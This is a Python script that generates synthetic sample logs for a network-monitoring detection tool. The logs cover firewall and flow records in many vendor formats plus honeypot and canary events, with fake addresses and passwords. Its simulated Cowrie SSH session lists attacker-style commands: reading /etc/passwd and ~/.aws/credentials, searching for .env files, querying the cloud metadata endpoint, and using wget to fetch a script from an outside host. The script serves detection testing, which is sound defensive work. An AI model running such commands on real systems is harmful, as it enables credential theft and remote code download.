# Copyright (c) 2026 Fran Rudes (@Erothan-11)
# SPDX-License-Identifier: GPL-3.0-or-later
"""Write the netwatch samples in examples/netwatch/: one log per format, plus Cowrie and OpenCanary.

    python3 tests/make_netwatch_sample.py

The zones are those of examples/netwatch.ini: users 10.10.0.0/16, servers
10.77.0.0/16, dmz 10.30.0.0/24, mgmt 10.40.0.0/24, ot 10.50.0.0/16 and
three cloud networks. Stories, one per format:

  netfilter    10.10.5.23 sweeps SSH over 40 servers in bursts with pauses
               (an agent), SYN only, dropped; plus ordinary DNS to the DCs
  filterlog    10.10.7.8 walks 100 ports of 10.77.2.5 at machine speed
  fortigate    10.77.3.14, a server, suddenly reaches 24 peers on web ports
               and SMB in bursts, after hours of 2-3 peers per window; the
               backup server 10.77.0.30 talks to 40 hosts (allowlisted as
               busy, every connection answered)
  paloalto     10.10.9.9 reaches Modbus and S7 on 10.50.1.10 (denied); the
               jump host 10.40.0.50 does the same legitimately
  stormshield  203.0.113.77 block-scans ten ports on twelve DMZ hosts
  checkpoint   10.10.12.4 probes 50 host:port pairs over 20 hours, dropped
  cef          the vulnerability scanner 10.40.0.10 (allowlisted) and LEEF
  zeek         10.10.14.2 hits RDP on 25 hosts once a second (a timer)
  netflow      v5 raw dump: 10.10.77.5 WinRM on 25 hosts; IPFIX in pcap:
               10.10.21.6 EtherNet/IP into the OT zone; v9 in pcap: normal
  nfdump       10.10.22.7 SNMP sweep over 8 hosts
  aws-vpc      10.60.1.15 SSH to 30 hosts, rejected
  azure-nsg    10.70.0.4 RDP to 22 hosts, denied (VNet flow log)
  gcp-vpc      10.80.0.5 Redis on 21 hosts, denied (firewall rule log)

Every address is from RFC 1918 or the documentation ranges, every name is
example.net, every serial is EXAMPLE, every password is fake.
"""

import json
import os
import random
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
OUT = os.path.join(ROOT, "examples", "netwatch")
if ROOT not in sys.path:
    sys.path.insert(0, ROOT)

from agentwall.netwatch import netflow  # noqa: E402

T0 = 1797242400.0          # 2026-12-14 10:00:00 UTC
FAKE_PASSWORDS = ("hunter2-EXAMPLE", "Passw0rd-EXAMPLE", "S3cretMysql-EXAMPLE", "letmein-EXAMPLE",
                  "public-EXAMPLE", "canary-http-EXAMPLE")


def bsd(t):
    g = time.gmtime(t)
    return "%s %2d %s" % (time.strftime("%b", g), g.tm_mday, time.strftime("%H:%M:%S", g))


def iso(t, frac=True):
    s = time.strftime("%Y-%m-%dT%H:%M:%S", time.gmtime(t))
    return s + (".%06dZ" % int(round((t % 1) * 1e6)) if frac else "Z")


def paced(t, n, burst=5, inner=0.12, pause=(4.0, 12.0), rnd=None):
    """Times for n targets in bursts with pauses between them."""
    rnd = rnd or random.Random(1)
    out = []
    for i in range(n):
        if i and i % burst == 0:
            t += rnd.uniform(*pause)
        elif i:
            t += inner + rnd.uniform(0, 0.05)
        out.append(t)
    return out


def netfilter():
    rnd = random.Random(2)
    lines = []
    for i, t in enumerate(paced(T0 + 60, 40, rnd=rnd)):
        lines.append("%s fw1 kernel: [%d.%06d] IPTABLES-DROP: IN=eth1 OUT=eth2 MAC=00:00:5e:00:53:01:00:00:5e:00:53:02:08:00 "
                     "SRC=10.10.5.23 DST=10.77.1.%d LEN=60 TOS=0x00 PREC=0x00 TTL=63 ID=%d DF PROTO=TCP SPT=%d DPT=22 "
                     "WINDOW=64240 RES=0x00 SYN URGP=0" % (bsd(t), 5000 + int(t - T0), int((t % 1) * 1e6), i + 1,
                                                          rnd.randint(1, 65000), 40000 + i))
    for i in range(30):
        t = T0 + i * 40
        lines.append("%s fw1 kernel: [%d.000000] FWD-ACCEPT: IN=eth1 OUT=eth2 SRC=10.10.5.%d DST=10.77.0.10 LEN=72 "
                     "TOS=0x00 PREC=0x00 TTL=63 ID=1 PROTO=UDP SPT=5%04d DPT=53 LEN=52" % (bsd(t), 5000 + i * 40,
                                                                                         30 + i % 5, i))
    # journal text (journalctl -k -o short-iso) and an nftables log prefix
    lines.append("2026-12-14T10:30:00+0000 fw1 kernel: nft-input-drop IN=eth0 OUT= SRC=198.51.100.7 DST=10.30.0.5 "
                 "LEN=40 TOS=0x00 PREC=0x00 TTL=50 ID=0 PROTO=TCP SPT=33000 DPT=23 WINDOW=1024 RES=0x00 SYN URGP=0")
    lines.sort(key=lambda s: s[:15])
    return "\n".join(lines) + "\n"


def filterlog():
    lines = []
    for i in range(100):
        t = T0 + 120 + i * 0.02
        dp = i + 1
        lines.append("<134>%s pf1.example.net filterlog[2211]: 5,,,1000000103,igb1,match,block,in,4,0x0,,64,%d,0,DF,6,"
                     "tcp,60,10.10.7.8,10.77.2.5,53%03d,%d,0,S,%d,,64240,,mss;sackOK;TS;nop;wscale"
                     % (bsd(t), 1000 + i, i, dp, 100000 + i))
    for i in range(10):
        t = T0 + 200 + i * 5
        lines.append("<134>%s pf1.example.net filterlog[2211]: 80,,,1000002620,igb0,match,pass,out,4,0x0,,64,1,0,DF,17,"
                     "udp,76,10.10.7.20,10.77.0.11,123,123,56" % bsd(t))
    # OPNsense, RFC 5424, IPv6
    lines.append("<134>1 2026-12-14T10:05:00+00:00 opn1.example.net filterlog 4120 - [meta sequenceId=\"1\"] "
                 "92,,,02f4bab031b57d1e30553ce08e0ec131,em0,match,block,in,6,0x00,0x00000,64,tcp,6,40,"
                 "2001:db8:10::5,2001:db8:20::9,50000,22,0,S,1,,1024,,")
    return "\n".join(lines) + "\n"


def fortigate():
    lines = []
    rnd = random.Random(3)

    def fg(t, src, dst, dport, action, rcvd, sid):
        lt = time.gmtime(t)
        return ('date=%s time=%s devname="fgt1" devid="FGT00EXAMPLE" eventtime=%d tz="+0000" logid="0000000013" '
                'type="traffic" subtype="forward" level="notice" vd="root" srcip=%s srcport=%d srcintf="servers" '
                'srcintfrole="lan" dstip=%s dstport=%d dstintf="servers2" dstintfrole="lan" sessionid=%d proto=6 '
                'action="%s" policyid=12 policytype="policy" service="tcp/%d" trandisp="noop" duration=1 '
                'sentbyte=60 rcvdbyte=%d sentpkt=1 rcvdpkt=%d'
                % (time.strftime("%Y-%m-%d", lt), time.strftime("%H:%M:%S", lt), int(t * 1e9), src, 40000 + sid % 9999,
                   dst, dport, sid, action, dport, rcvd * 60, rcvd))
    sid = 1000
    # hours of ordinary windows: 2-3 peers per 10 minutes
    for h in range(18):
        for k in range(3):
            sid += 1
            t = T0 - 6 * 3600 + h * 600 + k * 60
            lines.append(fg(t, "10.77.3.14", "10.77.0.%d" % (40 + k), 443, "close", 5, sid))
    burst = paced(T0 + 300, 24, burst=4, inner=0.3, pause=(5.0, 9.0), rnd=rnd)
    ports = (80, 443, 8080, 8443, 9090, 3000, 5000, 8000)
    for i, t in enumerate(burst):
        sid += 1
        dp = 445 if i in (3, 11, 19) else ports[i % len(ports)]
        lines.append(fg(t, "10.77.3.14", "10.77.%d.%d" % (6 + i // 10, 10 + i), dp, "close", 3, sid))
    for i in range(40):
        sid += 1
        lines.append(fg(T0 + 400 + i, "10.77.0.30", "10.77.7.%d" % (i + 1), 9102, "close", 20, sid))
    return "\n".join(lines) + "\n"


def paloalto():
    lines = []

    def pan(t, src, dst, dport, action, rpkts, reason, app, sz, dz, n):
        ts = time.strftime("%Y/%m/%d %H:%M:%S", time.gmtime(t))
        f = ["1", ts, "PAEXAMPLE0001", "TRAFFIC", "drop" if action == "deny" else "end", "2049", ts, src, dst,
             "0.0.0.0", "0.0.0.0", "it-to-ot" if action == "deny" else "jump-to-ot", "", "", app, "vsys1", sz, dz,
             "ethernet1/1", "ethernet1/2", "default", "", str(5000 + n), "1", str(40000 + n), str(dport), "0", "0",
             "0x0", "tcp", action, "60", "60", "0", "1", ts, "0", "any", "", str(n), "0x0", "10.0.0.0-10.255.255.255",
             "10.0.0.0-10.255.255.255", "", "1", str(rpkts), reason, "0", "0", "0", "0", "", "pa1.example.net",
             "from-policy"]
        return "<14>%s pa1.example.net %s" % (bsd(t), ",".join(f))
    for i, dp in enumerate((502, 502, 102, 102, 502)):
        lines.append(pan(T0 + 600 + i * 30, "10.10.9.9", "10.50.1.10", dp, "deny", 0, "policy-deny", "not-applicable",
                         "users", "ot", i))
    for i in range(5):
        lines.append(pan(T0 + 700 + i * 30, "10.40.0.50", "10.50.1.10", 502, "allow", 4, "tcp-fin", "modbus",
                         "mgmt", "ot", 10 + i))
    return "\n".join(lines) + "\n"


def stormshield():
    lines = []
    ports = (21, 22, 23, 25, 80, 110, 143, 443, 3306, 8080)
    n = 0
    for h in range(12):
        for p in ports:
            t = T0 + 900 + n * 0.3
            n += 1
            lines.append('id=firewall time="%s" fw="SNEXAMPLE00001" tz=+0000 startime="%s" pri=4 confid=01 slotlevel=2 '
                         'ruleid=7 srcif="Ethernet0" srcifname="out" ipproto=tcp dstif="Ethernet2" dstifname="dmz" '
                         'proto=%d src=203.0.113.77 srcport=%d srcportname=ephemeral_fw_tcp dst=10.30.0.%d dstport=%d '
                         'ipv=4 action=block logtype="filter"'
                         % (time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime(t)),
                            time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime(t)), p, 41000 + n, h + 1, p))
    lines.append('id=firewall time="2026-12-14 10:20:00" fw="SNEXAMPLE00001" tz=+0000 startime="2026-12-14 10:19:00" '
                 'pri=5 confid=01 slotlevel=2 ruleid=3 srcif="Ethernet1" srcifname="in" ipproto=tcp proto=https '
                 'src=10.10.3.3 srcport=50555 dst=10.30.0.2 dstport=443 dstportname=https ipv=4 sent=2827 rcvd=27284 '
                 'duration=10.18 action=pass logtype="connection"')
    return "\n".join(lines) + "\n"


def checkpoint():
    lines = []
    rnd = random.Random(4)
    n = 0
    for i in range(50):
        t = T0 - 20 * 3600 + i * 1440 + rnd.uniform(0, 300)
        dst = "10.77.%d.%d" % (8 + i % 5, 1 + i)
        dp = (22, 445, 3389, 8080, 5432)[i % 5]
        n += 1
        lines.append('<134>1 %s cpgw1.example.net CheckPoint 2850 - [action:"Drop"; flags:"411908"; ifdir:"inbound"; '
                     'ifname:"eth2"; logid:"0"; loguid:"{0x0,0x0,0x0,0x%x}"; origin:"10.0.0.254"; originsicname:"CN=cpgw1,'
                     'O=mgmt.example.net"; sequencenum:"%d"; time:"%d"; version:"5"; dst:"%s"; product:"VPN-1 & FireWall-1"; '
                     'proto:"6"; s_port:"%d"; service:"%d"; src:"10.10.12.4"]'
                     % (iso(t, False), n, n, int(t), dst, 50000 + i, dp))
    lines.append('<134>1 %s cpgw1.example.net CheckPoint 2850 - [action:"Accept"; ifdir:"outbound"; origin:"10.0.0.254"; '
                 'time:"%d"; dst:"10.77.0.10"; product:"VPN-1 & FireWall-1"; proto:"17"; s_port:"53000"; service:"53"; '
                 'src:"10.10.12.4"]' % (iso(T0, False), int(T0)))
    return "\n".join(lines) + "\n"


def cef():
    lines = []
    for i in range(100):
        t = T0 + 1000 + i * 0.5
        lines.append("CEF:0|ExampleVendor|ExampleFW|1.0|100|Traffic denied|5|rt=%d src=10.40.0.10 dst=10.77.9.%d spt=%d "
                     "dpt=%d proto=TCP act=deny dvchost=fw2.example.net msg=scan from the vulnerability scanner"
                     % (int(t * 1000), i + 1, 30000 + i, (22, 80, 443, 3389)[i % 4]))
    lines.append("<14>Dec 14 10:40:00 fw2.example.net CEF:0|Check Point|VPN-1 & FireWall-1|Check Point|Log|Drop|Unknown|"
                 "act=Drop deviceDirection=0 rt=1797244800000 src=10.10.30.3 dst=10.77.0.99 spt=50000 dpt=23 proto=6")
    lines.append("LEEF:2.0|Check Point|VPN-1 & FireWall-1|1.0|Drop|^|src=10.10.30.4^dst=10.77.0.98^srcPort=50001^"
                 "dstPort=23^proto=6^action=Drop^devTime=1797244801000")
    return "\n".join(lines) + "\n"


def zeek_tsv():
    head = ["#separator \\x09", "#set_separator\t,", "#empty_field\t(empty)", "#unset_field\t-", "#path\tconn",
            "#open\t2026-12-14-10-00-00",
            "#fields\tts\tuid\tid.orig_h\tid.orig_p\tid.resp_h\tid.resp_p\tproto\tservice\tduration\torig_bytes\t"
            "resp_bytes\tconn_state\tlocal_orig\tlocal_resp\tmissed_bytes\thistory\torig_pkts\torig_ip_bytes\t"
            "resp_pkts\tresp_ip_bytes\ttunnel_parents",
            "#types\ttime\tstring\taddr\tport\taddr\tport\tenum\tstring\tinterval\tcount\tcount\tstring\tbool\tbool\t"
            "count\tstring\tcount\tcount\tcount\tcount\tset[string]"]
    rows = []
    for i in range(25):
        t = T0 + 1500 + i * 1.0 + (0.003 if i % 2 else 0.0)
        rows.append("\t".join(["%.6f" % t, "CEXAMPLE%04d" % i, "10.10.14.2", str(52000 + i), "10.77.10.%d" % (i + 1),
                               "3389", "tcp", "-", "-", "-", "-", "S0", "T", "T", "0", "S", "1", "60", "0", "0",
                               "-"]))
    for i in range(10):
        t = T0 + 1600 + i * 13.7
        rows.append("\t".join(["%.6f" % t, "CNORMAL%04d" % i, "10.10.14.9", str(53000 + i), "10.77.0.50", "443", "tcp",
                               "ssl", "1.2", "800", "5000", "SF", "T", "T", "0", "ShADadFf", "8", "1200", "9",
                               "5600", "-"]))
    return "\n".join(head + rows + ["#close\t2026-12-14-11-00-00"]) + "\n"


def zeek_json():
    rows = []
    for i in range(5):
        rows.append(json.dumps({"ts": T0 + 1700 + i, "uid": "CJ%04d" % i, "id.orig_h": "10.10.14.10",
                                "id.orig_p": 54000 + i, "id.resp_h": "10.77.0.51", "id.resp_p": 22, "proto": "tcp",
                                "conn_state": "SF", "history": "ShADadFf", "orig_pkts": 20, "resp_pkts": 22}))
    return "\n".join(rows) + "\n"


def netflow_files():
    v5 = []
    for chunk in range(5):
        flows = []
        for i in range(5):
            k = chunk * 5 + i
            flows.append((T0 + 1800 + k * 0.4, "10.10.77.5", "10.77.11.%d" % (k + 1), 45000 + k, 5985, 6, 0x02, 1))
        v5.append(netflow.v5_datagram(flows, secs=int(T0 + 1800 + 30), seq=chunk * 5))
    ipfix = []
    otf = [(T0 + 1900 + k * 2.5, "10.10.21.6", "10.50.2.%d" % (k + 1), 46000 + k, 44818, 6, 0x02, 1) for k in range(6)]
    ipfix.append(netflow.ipfix_datagram(otf[:3], T0 + 1920, seq=0))
    ipfix.append(netflow.ipfix_datagram(otf[3:], T0 + 1930, with_template=False, seq=3))
    normal = [(T0 + 1950 + k, "10.10.21.%d" % (10 + k), "10.77.0.50", 47000 + k, 443, 6, 0x1B, 12) for k in range(6)]
    v9 = [netflow.v9_datagram(normal, T0 + 1960)]
    return (b"".join(v5), netflow.pcap_file(ipfix, "10.0.0.253", "10.40.0.30", T0 + 1920),
            netflow.pcap_file(v9, "10.0.0.252", "10.40.0.30", T0 + 1960))


def nfdump():
    lines = ["ts,te,td,sa,da,sp,dp,pr,flg,fwd,stos,ipkt,ibyt,opkt,obyt,in,out,sas,das,smk,dmk,dtos,dir,nh,nhb,svln,"
             "dvln,ismc,odmc,idmc,osmc,mpls1,mpls2,mpls3,mpls4,mpls5,mpls6,mpls7,mpls8,mpls9,mpls10,cl,sl,al,ra,eng,"
             "exid,tr"]
    for i in range(8):
        t = time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime(T0 + 2000 + i * 3))
        lines.append("%s,%s,0.000,10.10.22.7,10.77.12.%d,%d,161,UDP,......,0,0,1,78,0,0,3,4,0,0,24,24,0,0,0.0.0.0,"
                     "0.0.0.0,0,0,00:00:00:00:00:00,00:00:00:00:00:00,00:00:00:00:00:00,00:00:00:00:00:00,0-0-0,0-0-0,"
                     "0-0-0,0-0-0,0-0-0,0-0-0,0-0-0,0-0-0,0-0-0,0-0-0,0.000,0.000,0.000,10.0.0.253,0/0,1,%s.000"
                     % (t, t, i + 1, 51000 + i, t))
    lines += ["Summary", "flows,bytes,packets,avg_bps,avg_pps,avg_bpp", "8,624,8,0,0,78"]
    return "\n".join(lines) + "\n"


def aws():
    lines = ["version account-id interface-id srcaddr dstaddr srcport dstport protocol packets bytes start end action "
             "log-status"]
    for i in range(30):
        s = int(T0 + 2100 + (i // 10) * 60)
        lines.append("2 123456789012 eni-0example000000001 10.60.1.15 10.60.2.%d %d 22 6 1 60 %d %d REJECT OK"
                     % (i + 1, 49000 + i, s, s + 60))
    lines.append("2 123456789012 eni-0example000000002 - - - - - - - %d %d - NODATA" % (int(T0), int(T0) + 60))
    lines.append("2 123456789012 eni-0example000000003 10.60.1.20 10.60.0.10 50100 443 6 12 4000 %d %d ACCEPT OK"
                 % (int(T0) + 2100, int(T0) + 2160))
    return "\n".join(lines) + "\n"


def azure():
    tuples = ["%d,10.70.0.4,10.70.1.%d,%d,3389,6,I,D,NX,0,0,0,0" % (int((T0 + 2200 + i * 0.7) * 1000), i + 1, 50000 + i)
              for i in range(22)]
    ok = ["%d,10.70.0.9,10.70.1.1,50500,443,6,O,B,NX,0,0,0,0" % int((T0 + 2210) * 1000),
          "%d,10.70.0.9,10.70.1.1,50500,443,6,O,E,NX,10,4000,12,9000" % int((T0 + 2215) * 1000)]
    doc = {"records": [{"time": iso(T0 + 2260), "flowLogVersion": 4, "flowLogGUID": "00000000-0000-0000-0000-000000000000",
                        "macAddress": "00005E005301", "category": "FlowLogFlowEvent",
                        "flowLogResourceID": "/SUBSCRIPTIONS/00000000-0000-0000-0000-000000000000/RESOURCEGROUPS/"
                                             "EXAMPLE-RG/PROVIDERS/MICROSOFT.NETWORK/NETWORKWATCHERS/EXAMPLE/FLOWLOGS/"
                                             "VNETFLOWLOG",
                        "targetResourceID": "/subscriptions/00000000-0000-0000-0000-000000000000/resourceGroups/"
                                            "example-rg/providers/Microsoft.Network/virtualNetworks/example-vnet",
                        "operationName": "FlowLogFlowEvent",
                        "flowRecords": {"flows": [{"aclID": "00000000-0000-0000-0000-000000000001", "flowGroups": [
                            {"rule": "DenyRdpInside", "flowTuples": tuples},
                            {"rule": "AllowHttpsOut", "flowTuples": ok}]}]}}]}
    return json.dumps(doc, indent=2) + "\n"


def gcp():
    rows = []
    for i in range(21):
        t = T0 + 2300 + i * 0.9
        rows.append(json.dumps({"insertId": "example%04d" % i, "jsonPayload": {
            "connection": {"src_ip": "10.80.0.5", "src_port": 51000 + i, "dest_ip": "10.80.1.%d" % (i + 1),
                           "dest_port": 6379, "protocol": 6},
            "disposition": "DENIED", "rule_details": {"reference": "network:example-vpc/firewall:deny-redis",
                                                      "action": "DENY", "direction": "INGRESS"},
            "instance": {"project_id": "example-project", "vm_name": "redis-%d" % i, "zone": "europe-west1-b"}},
            "logName": "projects/example-project/logs/compute.googleapis.com%2Ffirewall",
            "timestamp": iso(t), "receiveTimestamp": iso(t + 2)}))
    rows.append(json.dumps({"jsonPayload": {"connection": {"src_ip": "10.80.0.6", "src_port": 52000,
                                                           "dest_ip": "10.80.0.7", "dest_port": 443, "protocol": 6},
                                            "start_time": iso(T0 + 2400), "end_time": iso(T0 + 2405),
                                            "bytes_sent": "4000", "packets_sent": "10", "reporter": "SRC"},
                            "logName": "projects/example-project/logs/compute.googleapis.com%2Fvpc_flows",
                            "timestamp": iso(T0 + 2406)}))
    return "\n".join(rows) + "\n"


def cowrie():
    ev = []

    def e(t, eid, sid, src, **kw):
        d = {"eventid": eid, "timestamp": iso(t), "session": sid, "src_ip": src, "sensor": "hp1.example.net"}
        d.update(kw)
        ev.append(d)
    # session 1: an agent from an internal host
    t = T0 + 3000
    s = "a1b2c3d4e5f6"
    e(t, "cowrie.session.connect", s, "10.10.5.23", src_port=51122, dst_ip="10.77.1.30", dst_port=22,
      protocol="ssh", message="New connection")
    e(t + 0.2, "cowrie.client.version", s, "10.10.5.23", version="SSH-2.0-paramiko_3.4.0")
    e(t + 0.3, "cowrie.client.kex", s, "10.10.5.23", hassh="00000000000000000000000000example",
      hasshAlgorithms="curve25519-sha256;aes128-ctr;hmac-sha2-256;none")
    e(t + 0.6, "cowrie.login.failed", s, "10.10.5.23", username="root", password=FAKE_PASSWORDS[0])
    e(t + 1.1, "cowrie.login.success", s, "10.10.5.23", username="admin", password=FAKE_PASSWORDS[1])
    script = [
        (3.0, "whoami"), (0.2, "id"), (0.2, "uname -a"), (0.3, "cat /etc/os-release"),
        (6.5, "# Let me check the running processes and network"), (0.2, "ps aux | head -n 20"),
        (0.3, "ss -tlnp 2>/dev/null"), (0.2, "ip addr"),
        (8.1, "echo \"--- users ---\"; cat /etc/passwd"), (0.3, "ls -la /home 2>/dev/null"),
        (0.2, "sudo -l 2>/dev/null || true"),
        (7.4, "find / -name \"*.env\" 2>/dev/null | head -n 20"), (0.3, "cat ~/.aws/credentials 2>/dev/null"),
        (0.4, "curl -s http://169.254.169.254/latest/meta-data/"),
        (9.0, "mysql -u root -p%s -e 'show databases'" % FAKE_PASSWORDS[2]), (0.3, "crontab -l"),
        (0.2, "wget -q http://198.51.100.20/tools.sh -O /tmp/t.sh"),
    ]
    tt = t + 1.5
    for gap, cmd in script:
        tt += gap
        e(tt, "cowrie.command.input", s, "10.10.5.23", input=cmd)
    e(tt + 0.5, "cowrie.session.file_download", s, "10.10.5.23", url="http://198.51.100.20/tools.sh",
      outfile="var/lib/cowrie/downloads/0example", shasum="0" * 63 + "1")
    e(tt + 3, "cowrie.session.closed", s, "10.10.5.23", duration=round(tt + 3 - t, 1))
    # session 2: a person from outside, slowly, with typos
    t = T0 + 4000
    s = "0f9e8d7c6b5a"
    src = "203.0.113.50"
    e(t, "cowrie.session.connect", s, src, src_port=40001, dst_ip="192.0.2.30", dst_port=22, protocol="ssh")
    e(t + 0.5, "cowrie.client.version", s, src, version="SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13")
    e(t + 4, "cowrie.login.failed", s, src, username="ubuntu", password=FAKE_PASSWORDS[3])
    e(t + 9, "cowrie.login.success", s, src, username="root", password=FAKE_PASSWORDS[3])
    for gap, cmd in ((11, "ls"), (23, "cd /tmp"), (17, "lss"), (31, "ls -l"), (44, "exit")):
        t += gap
        e(t + 9, "cowrie.command.input" if cmd != "lss" else "cowrie.command.failed", s, src, input=cmd)
    # session 3: connect only
    e(T0 + 5000, "cowrie.session.connect", "112233445566", "198.51.100.99", src_port=41000, dst_ip="192.0.2.30",
      dst_port=22, protocol="ssh")
    e(T0 + 5000.4, "cowrie.session.closed", "112233445566", "198.51.100.99", duration=0.4)
    return "\n".join(json.dumps(x) for x in ev) + "\n"


def opencanary():
    ev = []

    def e(t, code, src, dport, logdata=None, dst="10.77.1.40"):
        lt = time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime(t)) + ".%06d" % int((t % 1) * 1e6)
        ev.append({"dst_host": dst, "dst_port": dport, "local_time": lt, "local_time_adjusted": lt,
                   "logdata": logdata or {}, "logtype": code, "node_id": "canary-1.example.net",
                   "src_host": src, "src_port": 50000 + len(ev), "utc_time": lt})
    e(T0 + 3000, 1001, "", -1, {"msg": "Canary running"})
    for i, p in enumerate((21, 22, 80, 445, 3389, 5900)):
        e(T0 + 3010 + i * 0.2, 5001, "10.10.5.23", p, {"FIN": "", "ID": "1", "IN": "eth0", "LEN": "60", "PROTO": "TCP",
                                                         "SYN": "", "TTL": "63"})
    e(T0 + 3020, 5003, "10.10.5.23", 22, {"PROTO": "TCP", "TTL": "63"})
    e(T0 + 3100, 5000, "10.10.7.8", 445, {"AUDITACTION": "pread", "DOMAIN": "EXAMPLE", "FILENAME": "budget.xlsx",
                                          "HOST": "ws-7", "LOCALIP": "10.77.1.40", "REMOTEIP": "10.10.7.8",
                                          "SHARENAME": "finance", "STATUS": "ok", "USER": "jdoe-example"})
    e(T0 + 3200, 3001, "203.0.113.60", 80, {"HOSTNAME": "nas.example.net", "PATH": "/index.html",
                                            "USERAGENT": "python-requests/2.32.3", "USERNAME": "admin",
                                            "PASSWORD": FAKE_PASSWORDS[5]})
    e(T0 + 3300, 13001, "10.10.9.9", 161, {"COMMUNITY_STRING": FAKE_PASSWORDS[4], "REQUESTS": ["1.3.6.1.2.1.1.1.0"]})
    e(T0 + 3400, 8001, "10.10.9.9", 3306, {"USERNAME": "root", "PASSWORD": FAKE_PASSWORDS[2]})
    return "\n".join(json.dumps(x) for x in ev) + "\n"


def files():
    v5, ipfix_pcap, v9_pcap = netflow_files()
    return [("netfilter.log", netfilter()), ("pfsense-filterlog.log", filterlog()), ("fortigate.log", fortigate()),
            ("paloalto.log", paloalto()), ("stormshield.log", stormshield()), ("checkpoint.log", checkpoint()),
            ("cef.log", cef()), ("zeek-conn.log", zeek_tsv()), ("zeek-conn.json", zeek_json()),
            ("netflow-v5.bin", v5), ("ipfix.pcap", ipfix_pcap), ("netflow-v9.pcap", v9_pcap),
            ("nfdump.csv", nfdump()), ("aws-vpc-flow.log", aws()), ("azure-vnet-flow.json", azure()),
            ("gcp-firewall.jsonl", gcp()), ("cowrie.json", cowrie()), ("opencanary.log", opencanary())]


def main(out=OUT):
    os.makedirs(out, exist_ok=True)
    for name, data in files():
        path = os.path.join(out, name)
        if isinstance(data, bytes):
            with open(path, "wb") as f:
                f.write(data)
        else:
            with open(path, "w", encoding="utf-8", newline="\n") as f:
                f.write(data)
        print("wrote", path)


if __name__ == "__main__":
    main()
